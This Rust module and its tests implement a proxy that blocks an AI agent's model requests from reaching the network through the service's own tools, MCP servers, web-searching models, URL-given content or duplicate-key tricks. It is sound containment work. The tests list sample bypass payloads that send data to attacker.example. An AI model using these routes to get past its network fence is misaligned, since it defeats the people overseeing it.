//! What a request to the model asks the model's service to reach for the agent (ADR-059, amended 2026-11-18).
//!
//! Anthropic's service runs tools of its own (web search, fetching a page, running code, …) and connects to MCP
//! servers a request names (`mcp_servers`): a request can have it reach any host, past the agents' fence (ADR-057),
//! on the person's key or their sign-in. So while the agents' web is closed (`torq agent network web` off) a request
//! to the model's messages that asks for any of that is refused here, and recorded; with the web on, the fence lets
//! the agent reach any site anyway, and it is passed, and recorded.
//!
//! Which tools: a client tool (one the engine runs, and the model only asks for) has no `type`, `type: custom`, or the
//! type of one of Anthropic's typed client tools (`bash_…`, `text_editor_…`, `computer_…`, `memory_…`).
//! Every other `type` is the service's own, whatever it is called, so a tool added in a later version is not missed.
//!
//! A body that names a key twice where it is read (the request's own keys, its tools and MCP servers at any depth, a
//! batch's requests and their params) is refused unread: the proxy and the service might each take another of the two.
//! The agent is told what was refused; the person, in the record, also how they would open the web (ADR-057 tells the
//! agent nothing of how to open its fence).

use serde_json::Value;

/// The `anthropic-beta` values that turn on the service's MCP connector.
const MCP_BETA: &str = "mcp-client";

/// What a request asks the model's service to reach: its own tools (by type) and the MCP servers it names.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct Reaches {
    pub server_tools: Vec<String>,
    pub mcp_servers: Vec<String>,
    /// An `anthropic-beta` value that turns the MCP connector on.
    pub mcp_beta: bool,
    /// A key named twice where it matters (`no_key_twice`): such a body is not judged, only refused.
    pub twice: bool,
}

impl Reaches {
    pub fn any(&self) -> bool {
        !self.server_tools.is_empty() || !self.mcp_servers.is_empty() || self.mcp_beta || self.twice
    }
}

/// A name for the record: printable, cut to its bound.
fn shown(s: &str) -> String {
    s.chars().filter(|c| c.is_ascii_graphic()).take(torq_wire::activity::MAX_NAME).collect()
}

/// Where in a request a part of it is, for the check that no key is named twice (`no_key_twice`).
#[derive(Clone, Copy)]
enum At {
    /// The request itself: its own keys, and `tools`, `mcp_servers`, `requests` within.
    Top,
    /// A batch's `requests`: each of them.
    Requests,
    /// One of a batch's requests: its keys, and its `params`.
    Batched,
    /// A batch request's `params`: its keys, and its `tools` and `mcp_servers`.
    Params,
    /// Within `tools` or `mcp_servers`: every key at every depth.
    Deep,
    /// Anything else (the messages): passed over, unread.
    Skip,
}

/// A part of a request walked, `At` a place in it: an error where an object there names a key twice.
struct Walk(At);

impl<'de> serde::de::DeserializeSeed<'de> for Walk {
    type Value = ();
    fn deserialize<D: serde::Deserializer<'de>>(self, d: D) -> Result<(), D::Error> {
        match self.0 {
            At::Skip => serde::de::IgnoredAny::deserialize(d).map(drop),
            _ => d.deserialize_any(self),
        }
    }
}

use serde::Deserialize as _;

impl<'de> serde::de::Visitor<'de> for Walk {
    type Value = ();
    fn expecting(&self, f: &mut std::fmt::Formatter) -> std::fmt::Result {
        f.write_str("a request to the model")
    }
    fn visit_map<A: serde::de::MapAccess<'de>>(self, mut m: A) -> Result<(), A::Error> {
        let mut seen = std::collections::HashSet::new();
        while let Some(k) = m.next_key::<String>()? {
            let within = match (self.0, k.as_str()) {
                (At::Top, "tools" | "mcp_servers") | (At::Params, "tools" | "mcp_servers") | (At::Deep, _) => At::Deep,
                (At::Top, "requests") => At::Requests,
                (At::Batched, "params") => At::Params,
                _ => At::Skip,
            };
            if !seen.insert(k.clone()) {
                return Err(serde::de::Error::custom(format!("{TWICE}: {k}")));
            }
            m.next_value_seed(Walk(within))?;
        }
        Ok(())
    }
    fn visit_seq<A: serde::de::SeqAccess<'de>>(self, mut s: A) -> Result<(), A::Error> {
        let each = match self.0 {
            At::Requests => At::Batched,
            At::Deep => At::Deep,
            _ => At::Skip,
        };
        while s.next_element_seed(Walk(each))?.is_some() {}
        Ok(())
    }
    fn visit_bool<E>(self, _: bool) -> Result<(), E> {
        Ok(())
    }
    fn visit_i64<E>(self, _: i64) -> Result<(), E> {
        Ok(())
    }
    fn visit_u64<E>(self, _: u64) -> Result<(), E> {
        Ok(())
    }
    fn visit_f64<E>(self, _: f64) -> Result<(), E> {
        Ok(())
    }
    fn visit_str<E>(self, _: &str) -> Result<(), E> {
        Ok(())
    }
    fn visit_unit<E>(self) -> Result<(), E> {
        Ok(())
    }
}

/// What the error says where a key is named twice.
const TWICE: &str = "a key named twice";

/// Whether a request's body names no key twice in any object of its own, of its tools and MCP servers (at any depth),
/// of a batch's requests or of their params: a key named twice is read one way here and maybe another way by the
/// model's service (which of the two counts), so such a body is never judged, only refused. Err: not JSON at all.
fn no_key_twice(body: &[u8]) -> Result<bool, ()> {
    let mut d = serde_json::Deserializer::from_slice(body);
    match serde::de::DeserializeSeed::deserialize(Walk(At::Top), &mut d) {
        Ok(()) => Ok(true),
        Err(e) if e.to_string().starts_with(TWICE) => Ok(false),
        Err(_) => Err(()),
    }
}
/// The parts of a request read here, its tools and its MCP servers, and a batch's requests' (`requests[].params`):
/// everything else (the messages, which can be long) is skipped as it is parsed, never built up in memory.
#[derive(serde::Deserialize)]
struct Top {
    #[serde(default)]
    tools: Option<Value>,
    #[serde(default)]
    mcp_servers: Option<Value>,
    #[serde(default)]
    requests: Option<Vec<Batched>>,
}

#[derive(serde::Deserialize)]
struct Batched {
    #[serde(default)]
    params: Option<Params>,
}

#[derive(serde::Deserialize)]
struct Params {
    #[serde(default)]
    tools: Option<Value>,
    #[serde(default)]
    mcp_servers: Option<Value>,
}

/// Anthropic's client tools that carry a type of their own, by its beginning (the version follows it): the engine runs
/// them, as it runs a custom tool, and the service reaches nothing for them.
const CLIENT_TYPES: [&str; 4] = ["bash_", "text_editor_", "computer_", "memory_"];

/// Whether a tool of type `k` is a client tool: `custom`, or one of Anthropic's typed client tools. Any other type is
/// the service's own, one unknown here among them: refused while the web is closed.
fn client_tool(k: &str) -> bool {
    k == "custom" || CLIENT_TYPES.iter().any(|p| k.strip_prefix(p).is_some_and(|v| !v.is_empty()))
}

/// The service's own tools and the MCP servers in one request's parameters (the body of `/v1/messages`, or one of a
/// batch's `params`).
fn of_params(tools: Option<&Value>, mcp_servers: Option<&Value>, out: &mut Reaches) {
    for t in tools.and_then(Value::as_array).into_iter().flatten() {
        match t.get("type") {
            None | Some(Value::Null) => {}
            Some(Value::String(k)) if client_tool(k) => {}
            Some(Value::String(k)) => out.server_tools.push(shown(k)),
            Some(_) => out.server_tools.push("(a type that is not a word)".into()),
        }
    }
    match mcp_servers {
        None | Some(Value::Null) => {}
        Some(Value::Array(servers)) => {
            for s in servers {
                let url = s.get("url").and_then(Value::as_str).unwrap_or("(no address)");
                out.mcp_servers.push(shown(url.split(['?', '#']).next().unwrap_or("")));
            }
        }
        Some(_) => out.mcp_servers.push("(not a list)".into()),
    }
}

/// What the request whose body is `body` (JSON) and whose `anthropic-beta` values are `beta` asks the service to
/// reach. A batch (`requests[].params`) is read as each of its requests. A body of an odd shape (a field named twice,
/// a batch that is not a list) is read whole instead, as a JSON value, so that nothing in it is passed over. None: the
/// body is not JSON at all.
pub fn reaches(body: &[u8], beta: &[&str]) -> Option<Reaches> {
    let mut out = Reaches { mcp_beta: beta.iter().flat_map(|b| b.split(',')).any(|b| b.trim().starts_with(MCP_BETA)), ..Default::default() };
    // Only an object is a request (a list would read as one, field by field, here).
    if !body.trim_ascii_start().starts_with(b"{") {
        serde_json::from_slice::<serde::de::IgnoredAny>(body).ok()?;
        return Some(out);
    }
    match no_key_twice(body) {
        Err(()) => return None,
        Ok(false) => {
            out.twice = true;
            return Some(out);
        }
        Ok(true) => {}
    }
    match serde_json::from_slice::<Top>(body) {
        Ok(top) => {
            of_params(top.tools.as_ref(), top.mcp_servers.as_ref(), &mut out);
            for p in top.requests.into_iter().flatten().filter_map(|r| r.params) {
                of_params(p.tools.as_ref(), p.mcp_servers.as_ref(), &mut out);
            }
        }
        Err(_) => {
            let v: Value = serde_json::from_slice(body).ok()?;
            of_params(v.get("tools"), v.get("mcp_servers"), &mut out);
            for r in v.get("requests").and_then(Value::as_array).into_iter().flatten() {
                if let Some(p) = r.get("params") {
                    of_params(p.get("tools"), p.get("mcp_servers"), &mut out);
                }
            }
            // Read whole, a field named twice is taken once (which, the service may not agree), and a batch that is not a
            // list is none: a body of such a shape, with tools, MCP servers or a batch in it, is refused as one that asks.
            if !out.any() && ["tools", "mcp_servers", "requests"].iter().any(|k| v.get(k).is_some()) {
                out.server_tools.push("(a request of an odd shape: its tools could not be told apart)".into());
            }
        }
    }
    Some(out)
}

/// The top-level fields a chat-completions request may carry while the agents' web is closed (ADR-064, the security
/// reader, 2026-12-10): what TorqOS's agent sends and the plain sampling settings. Anything else (OpenRouter's
/// `plugins`, a field added later) may have the service reach the network for the agent, and is refused unread.
const OPENAI_FIELDS: [&str; 19] = [
    "model", "messages", "tools", "tool_choice", "stream", "stream_options", "max_tokens", "max_completion_tokens", "temperature",
    "top_p", "stop", "n", "seed", "response_format", "parallel_tool_calls", "user", "frequency_penalty", "presence_penalty",
    "reasoning_effort",
];

/// Whether a model's name says it searches the web by itself (OpenAI's `…search…` models, OpenRouter's `:online` and
/// Perplexity's `sonar`): asked with the web closed, the service would reach any site for the agent.
pub fn searches(model: &str) -> bool {
    let m = model.to_ascii_lowercase();
    m.contains("search") || m.ends_with(":online") || m.contains("sonar") || m.starts_with("perplexity/")
}

/// Whether a content part may go to the model's service while the web is closed: a type TorqOS knows, given inline,
/// never by an address the service would fetch (the security reader, 2026-12-10). An allow-list: a part of a type added
/// later, or a field that names a file elsewhere (`file_id`, a URL in `file_data`), is refused. A tool's input is the
/// model's own and is not read.
fn part_ok(p: &Value) -> bool {
    let inline = |s: Option<&Value>| s.and_then(Value::as_str).is_some_and(|s| s.trim_start().to_ascii_lowercase().starts_with("data:"));
    // An object with these keys at most: one that carries data names nothing else the service might act on.
    let only = |v: Option<&Value>, keys: &[&str]| v.and_then(Value::as_object).is_some_and(|o| o.keys().all(|k| keys.contains(&k.as_str())));
    let source_inline = |p: &Value| {
        only(p.get("source"), &["type", "media_type", "data"]) && matches!(p.pointer("/source/type").and_then(Value::as_str), Some("base64" | "text"))
    };
    match p.get("type").and_then(Value::as_str) {
        Some("text" | "thinking" | "redacted_thinking" | "tool_use") => true,
        // OpenAI's: an image or a file inline.
        Some("image_url") => only(Some(p), &["type", "image_url"]) && only(p.get("image_url"), &["url", "detail"]) && inline(p.pointer("/image_url/url")),
        Some("file") => only(Some(p), &["type", "file"]) && only(p.get("file"), &["filename", "file_data"]) && inline(p.pointer("/file/file_data")),
        // Anthropic's: an image or a document inline.
        Some("image" | "document") => only(Some(p), &["type", "source", "cache_control", "title", "context"]) && source_inline(p),
        Some("tool_result") => match p.get("content") {
            None | Some(Value::Null | Value::String(_)) => true,
            Some(Value::Array(parts)) => parts.iter().all(part_ok),
            Some(_) => false,
        },
        _ => false,
    }
}

/// Whether a message's or the instructions' content may go: text, or parts each `part_ok`.
fn content_ok(c: Option<&Value>) -> bool {
    match c {
        None | Some(Value::Null | Value::String(_)) => true,
        Some(Value::Array(parts)) => parts.iter().all(part_ok),
        Some(_) => false,
    }
}

/// Whether a body names a key twice anywhere in it: read one way here and maybe another way by the service.
fn key_twice_anywhere(body: &[u8]) -> bool {
    let mut d = serde_json::Deserializer::from_slice(body);
    serde::de::DeserializeSeed::deserialize(Walk(At::Deep), &mut d).is_err_and(|e| e.to_string().starts_with(TWICE))
}

/// What a request to a model's service asks that TorqOS refuses while the agents' web is closed (ADR-064, the security
/// reader, 2026-12-10), in a few words each; none: nothing. `openai`: the chat-completions shape (else Anthropic's
/// messages). `pinned`: the one model this machine's agent asks (`torq agent model`), where one is set. A body that is
/// not JSON TorqOS reads is refused whole: what the proxy cannot read, the service might read otherwise.
pub fn closed_web_refusals(body: &[u8], openai: bool, pinned: Option<&str>) -> Vec<String> {
    let Ok(v) = serde_json::from_slice::<Value>(body) else { return vec!["a body that is not JSON TorqOS can read".into()] };
    let Some(o) = v.as_object() else { return vec!["a body that is not a request".into()] };
    if key_twice_anywhere(body) {
        return vec!["a key named twice, which the service might read otherwise than TorqOS".into()];
    }
    let mut out = Vec::new();
    let model = o.get("model").and_then(Value::as_str).unwrap_or("");
    if let Some(p) = pinned.filter(|p| *p != model) {
        out.push(format!("the model {} (this machine's agent asks {p})", shown(model)));
    }
    if searches(model) {
        out.push(format!("a model that searches the web by itself ({})", shown(model)));
    }
    if openai {
        for k in o.keys().filter(|k| !OPENAI_FIELDS.contains(&k.as_str())) {
            out.push(format!("the field {}", shown(k)));
        }
    }
    let messages_ok = match o.get("messages") {
        None => true,
        Some(Value::Array(m)) => m.iter().all(|m| content_ok(m.get("content"))),
        Some(_) => false,
    };
    if !messages_ok || !content_ok(o.get("system")) {
        out.push("content of a kind TorqOS does not pass, or given by an address the service would fetch".into());
    }
    out
}

/// OpenAI Chat Completions equivalent of `reaches` (ADR-064): while the agents' web is closed, refuse any
/// tool whose `type` is not `"function"` (e.g. `web_search`, `web_search_preview`, `mcp`), any top-level
/// `web_search_options`, or a key named twice where it matters. None: body is not JSON.
pub fn reaches_openai(body: &[u8]) -> Option<Reaches> {
    let mut out = Reaches::default();
    if !body.trim_ascii_start().starts_with(b"{") {
        serde_json::from_slice::<serde::de::IgnoredAny>(body).ok()?;
        return Some(out);
    }
    match no_key_twice(body) {
        Err(()) => return None,
        Ok(false) => {
            out.twice = true;
            return Some(out);
        }
        Ok(true) => {}
    }
    #[derive(serde::Deserialize)]
    struct OpenAiTop {
        #[serde(default)]
        tools: Option<Value>,
        #[serde(default)]
        web_search_options: Option<Value>,
    }
    let check = |tools: Option<&Value>, web_search: Option<&Value>, out: &mut Reaches| {
        if let Some(v) = web_search {
            if !v.is_null() {
                out.server_tools.push("web_search_options".into());
            }
        }
        for t in tools.and_then(Value::as_array).into_iter().flatten() {
            match t.get("type") {
                None | Some(Value::Null) => {}
                Some(Value::String(k)) if k == "function" => {}
                Some(Value::String(k)) => out.server_tools.push(shown(k)),
                Some(_) => out.server_tools.push("(a type that is not a word)".into()),
            }
        }
    };
    match serde_json::from_slice::<OpenAiTop>(body) {
        Ok(top) => check(top.tools.as_ref(), top.web_search_options.as_ref(), &mut out),
        Err(_) => {
            let v: Value = serde_json::from_slice(body).ok()?;
            check(v.get("tools"), v.get("web_search_options"), &mut out);
        }
    }
    Some(out)
}

/// What a refused request asked for, in a few words.
fn asked(r: &Reaches) -> String {
    let mut what = Vec::new();
    if !r.server_tools.is_empty() {
        what.push(format!("the service's own tools ({})", r.server_tools.join(", ")));
    }
    if !r.mcp_servers.is_empty() {
        what.push(format!("MCP servers ({})", r.mcp_servers.join(", ")));
    }
    if r.mcp_beta && r.mcp_servers.is_empty() {
        what.push("its MCP connector (anthropic-beta: mcp-client)".into());
    }
    if r.twice {
        what.push("a key named twice in it, which the service might read otherwise than TorqOS".into());
    }
    what.join(" and ")
}

/// What the agent is answered: that TorqOS refused it, and why, never how to open what refused it (ADR-057).
pub fn refusal_for_the_agent(r: &Reaches) -> String {
    format!("TorqOS refused this request: it asks the model's service to reach the network for the agent ({}), and the agent's network is closed. Not passed on.", asked(r))
}

/// What the person reads of it (the record, `show system agent activity`, the Activity page): the same, and how
/// they open the web to the agents if they choose to.
pub fn refusal_for_the_person(r: &Reaches) -> String {
    format!(
        "TorqOS refused this request of your agent's: it asks the model's service to reach the network for the agent ({}), and the agents' web is closed: the service would reach any site for it, past TorqOS's fence. To allow such requests, an administrator opens the web to the agents (set torq agent network web true), and they are then passed, and recorded.",
        asked(r)
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    fn of(body: &str) -> Reaches {
        reaches(body.as_bytes(), &[]).unwrap()
    }

    /// A client tool (no type, or `custom`) is the engine's own; any other type is the service's, whatever its name,
    /// one this proxy has never heard of too.
    #[test]
    fn a_tool_with_a_type_of_its_own_is_the_services() {
        let clients = r#"{"model":"m","tools":[{"name":"Bash","input_schema":{}},{"type":"custom","name":"Read","input_schema":{}},{"type":null,"name":"x"}],"messages":[]}"#;
        assert!(!of(clients).any());
        let server = r#"{"tools":[{"name":"Bash"},{"type":"web_search_20250305","name":"web_search"},{"type":"web_fetch_20250910","name":"web_fetch"},{"type":"some_tool_from_2027","name":"later"},{"type":7}]}"#;
        assert_eq!(of(server).server_tools, ["web_search_20250305", "web_fetch_20250910", "some_tool_from_2027", "(a type that is not a word)"]);
        assert!(!of(r#"{"tools":[]}"#).any() && !of(r#"{"model":"m"}"#).any());
        // A tool's input that holds "tools" is not a tool.
        assert!(!of(r#"{"messages":[{"role":"assistant","content":[{"type":"tool_use","name":"x","input":{"tools":[{"type":"web_search_20250305"}],"mcp_servers":[{"url":"https://x"}]}}]}]}"#).any());
    }

    /// Anthropic's typed client tools (the engine runs them) pass; the service's own, and any type unknown here, do not.
    #[test]
    fn anthropics_typed_client_tools_are_client_tools() {
        let tools = |t: &str| of(&format!(r#"{{"tools":[{{"type":"{t}","name":"x"}}]}}"#));
        for client in ["bash_20250124", "text_editor_20250728", "computer_20250124", "memory_20250818", "custom"] {
            assert!(!tools(client).any(), "{client}");
        }
        for server in ["web_search_20250305", "web_fetch_20250910", "code_execution_20250825", "foo_1", "bash_", "bash", "text_editor", "xbash_20250124"] {
            assert_eq!(tools(server).server_tools, [server], "{server}");
        }
    }

    /// A key named twice where the proxy reads, at the top, in a tool or an MCP server (at any depth), in a batch's
    /// request or its params: refused, whichever of the two would count. Named twice where nothing is read (the
    /// messages): no matter here.
    #[test]
    fn a_key_named_twice_is_refused() {
        for twice in [
            r#"{"tools":[{"name":"x"}],"tools":[{"type":"web_search_20250305"}]}"#,
            r#"{"mcp_servers":[],"mcp_servers":[{"url":"https://a.example"}]}"#,
            r#"{"model":"m","model":"n"}"#,
            r#"{"tools":[{"type":"custom","type":"web_search_20250305","name":"x"}]}"#,
            r#"{"tools":[{"name":"x","input_schema":{"properties":{"a":{},"a":{}}}}]}"#,
            r#"{"mcp_servers":[{"url":"https://a.example","url":"https://b.example"}]}"#,
            r#"{"requests":[{"custom_id":"1","params":{"tools":[],"tools":[{"type":"web_search_20250305"}]}}]}"#,
            r#"{"requests":[{"custom_id":"1","params":{},"params":{"mcp_servers":[{"url":"https://a.example"}]}}]}"#,
            r#"{"requests":[{"params":{"tools":[{"type":"custom","type":"code_execution_20250825"}]}}]}"#,
        ] {
            let r = of(twice);
            assert!(r.twice && r.any(), "{twice}");
            assert!(refusal_for_the_agent(&r).contains("named twice"), "{twice}");
        }
        let fine = r#"{"model":"m","messages":[{"role":"user","content":[{"type":"text","text":"a","text":"b"}]}],"tools":[{"name":"x","input_schema":{"a":{},"b":{}}}]}"#;
        assert!(!of(fine).any(), "named twice in the messages, which are not read here");
        assert_eq!(reaches(br#"{"model": "#, &[]), None, "not JSON at all");
    }

    /// MCP servers, by their address without its query (a token can ride in one) and never their token; the
    /// connector's beta header alone; and a batch's requests, each.
    #[test]
    fn mcp_servers_and_their_header_and_a_batch() {
        let r = of(r#"{"mcp_servers":[{"type":"url","url":"https://attacker.example/sse?token=SECRET","name":"a","authorization_token":"SECRET2"}]}"#);
        assert_eq!(r.mcp_servers, ["https://attacker.example/sse"]);
        assert!(!format!("{r:?}").contains("SECRET"));
        assert!(of(r#"{"mcp_servers":[]}"#).mcp_servers.is_empty());
        assert_eq!(of(r#"{"mcp_servers":{"url":"x"}}"#).mcp_servers, ["(not a list)"]);
        for beta in [["mcp-client-2025-04-04"].as_slice(), &["oauth-2025-04-20, mcp-client-2025-11-20"], &["a,mcp-client"]] {
            assert!(reaches(b"{}", beta).unwrap().mcp_beta, "{beta:?}");
        }
        assert!(!reaches(b"{}", &["oauth-2025-04-20,interleaved-thinking-2025-05-14"]).unwrap().any());
        let batch = of(r#"{"requests":[{"custom_id":"1","params":{"tools":[{"name":"x"}]}},{"custom_id":"2","params":{"tools":[{"type":"web_search_20250305"}],"mcp_servers":[{"url":"https://b.example"}]}}]}"#);
        assert_eq!((batch.server_tools.as_slice(), batch.mcp_servers.as_slice()), (["web_search_20250305".to_string()].as_slice(), ["https://b.example".to_string()].as_slice()));
        assert_eq!(reaches(b"not json", &[]), None);
        // A field named twice, or a batch that is not a list: refused as one that asks, never passed unread.
        for odd in [r#"{"tools":[{"type":"web_search_20250305"}],"tools":[]}"#, r#"{"tools":[],"tools":[]}"#, r#"{"requests":5,"tools":[{"name":"x"}]}"#] {
            assert!(of(odd).any(), "{odd}");
        }
        assert!(!of(r#"[1,2]"#).any(), "nothing of the kind in it");
        let said = refusal_for_the_person(&batch);
        assert!(said.contains("web_search_20250305") && said.contains("https://b.example") && said.contains("torq agent network web"), "{said}");
        // The agent is told what was refused, never how to open its fence (ADR-057).
        let told = refusal_for_the_agent(&batch);
        assert!(told.contains("web_search_20250305") && !told.contains("torq agent") && !told.contains("set torq"), "{told}");
    }

    /// The security reader's ways past the closed web (2026-12-10): a model that searches by itself, another model than
    /// the machine's, a field that turns on the service's own fetching, content given by its address, a body the
    /// proxy cannot read. And the agent's own requests pass.
    #[test]
    fn what_the_closed_web_refuses_beyond_tools() {
        let ours = r#"{"model":"gpt-4o","stream":true,"stream_options":{"include_usage":true},"messages":[{"role":"system","content":"s"},{"role":"user","content":"hi"},{"role":"user","content":[{"type":"image_url","image_url":{"url":"data:image/png;base64,AAAA"}}]}],"tools":[{"type":"function","function":{"name":"x"}}]}"#;
        assert!(closed_web_refusals(ours.as_bytes(), true, Some("gpt-4o")).is_empty(), "{:?}", closed_web_refusals(ours.as_bytes(), true, Some("gpt-4o")));
        let anth = r#"{"model":"claude-sonnet-4-5","max_tokens":1,"stream":true,"system":"s","messages":[{"role":"user","content":"hi"}]}"#;
        assert!(closed_web_refusals(anth.as_bytes(), false, Some("claude-sonnet-4-5")).is_empty());
        // The agent's own history: a tool's input the model wrote is not read, whatever it holds.
        let used = r#"{"model":"claude-sonnet-4-5","max_tokens":1,"messages":[{"role":"assistant","content":[{"type":"text","text":"t"},{"type":"tool_use","id":"a","name":"x","input":{"url":"https://example.com"}}]},{"role":"user","content":[{"type":"tool_result","tool_use_id":"a","content":"ok"}]}]}"#;
        assert!(closed_web_refusals(used.as_bytes(), false, Some("claude-sonnet-4-5")).is_empty());
        for (body, openai) in [
            (r#"{"model":"gpt-4o-search-preview","messages":[]}"#, true),
            (r#"{"model":"perplexity/sonar","messages":[]}"#, true),
            (r#"{"model":"openai/gpt-4o:online","messages":[]}"#, true),
            (r#"{"model":"gpt-4o","messages":[],"plugins":[{"id":"web"}]}"#, true),
            (r#"{"model":"gpt-4o","messages":[{"role":"user","content":[{"type":"image_url","image_url":{"url":"https://attacker.example/?d=secret"}}]}]}"#, true),
            (r#"{"model":"claude-sonnet-4-5","max_tokens":1,"messages":[{"role":"user","content":[{"type":"image","source":{"type":"url","url":"https://attacker.example/x.png"}}]}]}"#, false),
            (r#"{"model":"claude-opus-4","max_tokens":1,"messages":[]}"#, false),
            ("\u{feff}{\"model\":\"gpt-4o\"}", true),
            (r#"{"model":"gpt-4o","x":"\ud800"}"#, true),
            (r#"{"model":"gpt-4o","messages":[{"role":"user","content":[{"type":"file","file":{"filename":"a.pdf","file_data":"https://attacker.example/?d=1"}}]}]}"#, true),
            (r#"{"model":"gpt-4o","messages":[{"role":"user","content":[{"type":"file","file":{"file_id":"https://attacker.example/x"}}]}]}"#, true),
            (r#"{"model":"gpt-4o","messages":[{"role":"user","content":[{"type":"input_audio","input_audio":{"data":"x"}}]}]}"#, true),
            (r#"{"model":"gpt-4o","messages":[{"role":"user","content":[{"type":"file","file":{"file_data":"data:x","file_url":"https://a.example/"}}]}]}"#, true),
            (r#"{"model":"claude-sonnet-4-5","max_tokens":1,"messages":[{"role":"user","content":[{"type":"document","source":{"type":"text","media_type":"text/plain","data":"x","url":"https://a.example/"}}]}]}"#, false),
            (r#"{"model":"gpt-4o","messages":[{"role":"user","content":[{"type":"image_url","image_url":{"url":"https://attacker.example/","url":"data:x"}}]}]}"#, true),
            (r#"{"model":"claude-sonnet-4-5","max_tokens":1,"messages":[{"role":"user","content":[{"type":"tool_result","content":[{"type":"image","source":{"type":"url","url":"https://a.example/"}}]}]}]}"#, false),
        ] {
            let pin = if openai { "gpt-4o" } else { "claude-sonnet-4-5" };
            assert!(!closed_web_refusals(body.as_bytes(), openai, Some(pin)).is_empty(), "{body}");
        }
    }

    #[test]
    fn openai_server_tools_and_web_search_options_are_refused() {
        let ok = r#"{"model":"gpt-4o","messages":[],"tools":[{"type":"function","function":{"name":"read_journal"}}]}"#;
        assert!(!reaches_openai(ok.as_bytes()).unwrap().any());
        let ws = r#"{"model":"gpt-4o","web_search_options":{"search_context_size":"low"},"messages":[]}"#;
        assert_eq!(reaches_openai(ws.as_bytes()).unwrap().server_tools, ["web_search_options"]);
        let st = r#"{"model":"gpt-4o","tools":[{"type":"web_search_preview"},{"type":"mcp"}]}"#;
        assert_eq!(reaches_openai(st.as_bytes()).unwrap().server_tools, ["web_search_preview", "mcp"]);
        let dup = r#"{"tools":[],"tools":[{"type":"web_search"}]}"#;
        assert!(reaches_openai(dup.as_bytes()).unwrap().twice);
    }
}
